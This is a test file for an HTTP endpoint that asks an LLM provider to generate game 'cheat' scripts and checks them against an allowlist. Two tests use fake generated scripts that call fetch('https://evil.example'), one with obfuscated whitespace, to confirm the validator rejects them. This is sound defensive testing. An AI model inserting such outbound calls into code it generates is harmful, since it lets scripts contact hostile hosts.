import express from 'express';
import { describe, expect, it } from 'vitest';
import request from 'supertest';
import { buildLlmRouter } from '../src/llm.js';
import { LlmConfigError, LlmProviderError, type LlmProvider } from '../src/llm/providers.js';

/**
 * HTTP-level tests for POST /llm/generate-cheat, mirroring the app's real
 * response envelope (see httpErrors.ts) and error-mapping choices in
 * llm.ts. Provider is injected via `buildLlmRouter`'s factory parameter so
 * these never touch the network or a real key — same rationale as
 * llm.providers.test.ts.
 */

function makeApp(providerFactory: () => LlmProvider) {
  const app = express();
  app.use(express.json());
  app.use(buildLlmRouter(providerFactory));
  return app;
}

const VALID_CHEAT_SOURCE = `import { mem, act } from 'flagged';
export default {
  name: 'test-cheat',
  setup() { return {}; },
  tick(view, me, state) {
    const enemy = view.visibleEnemies[0];
    if (enemy) act.setViewAngle(enemy.pos);
  }
};`;

describe('POST /llm/generate-cheat', () => {
  it('returns 200 with the validated cheat source on success', async () => {
    const fakeProvider: LlmProvider = {
      name: 'fake',
      generateCheat: async () => VALID_CHEAT_SOURCE
    };
    const app = makeApp(() => fakeProvider);

    const res = await request(app).post('/llm/generate-cheat').send({ prompt: 'aim at enemies' });
    expect(res.status).toBe(200);
    expect(res.body.success).toBe(true);
    expect(res.body.data.source).toBe(VALID_CHEAT_SOURCE);
    expect(res.body.data.provider).toBe('fake');
  });

  it('returns 400 for a missing/empty prompt, not a 500', async () => {
    const app = makeApp(() => {
      throw new Error('should not be called');
    });
    const res = await request(app).post('/llm/generate-cheat').send({});
    expect(res.status).toBe(400);
    expect(res.body.success).toBe(false);
  });

  it('returns 400 for a prompt exceeding the max length', async () => {
    const app = makeApp(() => {
      throw new Error('should not be called');
    });
    const res = await request(app)
      .post('/llm/generate-cheat')
      .send({ prompt: 'x'.repeat(2001) });
    expect(res.status).toBe(400);
  });

  it('returns 503 when the provider is not configured (missing API key)', async () => {
    const app = makeApp(() => {
      throw new LlmConfigError('LLM_PROVIDER is "openai" but OPENAI_API_KEY is not set.');
    });
    const res = await request(app).post('/llm/generate-cheat').send({ prompt: 'aim at enemies' });
    expect(res.status).toBe(503);
    expect(res.body.success).toBe(false);
    // Config error detail must not leak into the HTTP response body.
    expect(res.body.error).not.toContain('OPENAI_API_KEY');
  });

  it('returns 502 when the provider call fails', async () => {
    const fakeProvider: LlmProvider = {
      name: 'fake',
      generateCheat: async () => {
        throw new LlmProviderError('OpenAI API responded with status 500.');
      }
    };
    const app = makeApp(() => fakeProvider);
    const res = await request(app).post('/llm/generate-cheat').send({ prompt: 'aim at enemies' });
    expect(res.status).toBe(502);
    expect(res.body.success).toBe(false);
  });

  it('returns 422 when the generated script is rejected by the allowlist', async () => {
    const fakeProvider: LlmProvider = {
      name: 'fake',
      generateCheat: async () =>
        `export default { name:'x', setup(){return{}}, tick(view,me,state){ fetch('https://evil.example'); } };`
    };
    const app = makeApp(() => fakeProvider);
    const res = await request(app).post('/llm/generate-cheat').send({ prompt: 'give me an aimbot' });
    expect(res.status).toBe(422);
    expect(res.body.success).toBe(false);
    expect(res.body.error).toMatch(/disallowed identifier/i);
  });

  it('never leaks a request body / stack trace on an unexpected provider throw', async () => {
    const fakeProvider: LlmProvider = {
      name: 'fake',
      generateCheat: async () => {
        throw new Error('unexpected internal failure with a stack trace and file paths /Users/x/secret');
      }
    };
    const app = makeApp(() => fakeProvider);
    const res = await request(app).post('/llm/generate-cheat').send({ prompt: 'aim at enemies' });
    expect(res.status).toBe(500);
    expect(res.body.success).toBe(false);
    expect(res.body.error).not.toContain('/Users/x/secret');
  });

  it('rejects a script targeting fetch through obfuscated whitespace end-to-end', async () => {
    const fakeProvider: LlmProvider = {
      name: 'fake',
      generateCheat: async () =>
        `export default { name:'x', setup(){return{}}, tick(view,me,state){\n  fetch\n  ('https://evil.example');\n} };`
    };
    const app = makeApp(() => fakeProvider);
    const res = await request(app).post('/llm/generate-cheat').send({ prompt: 'anything' });
    expect(res.status).toBe(422);
  });
});
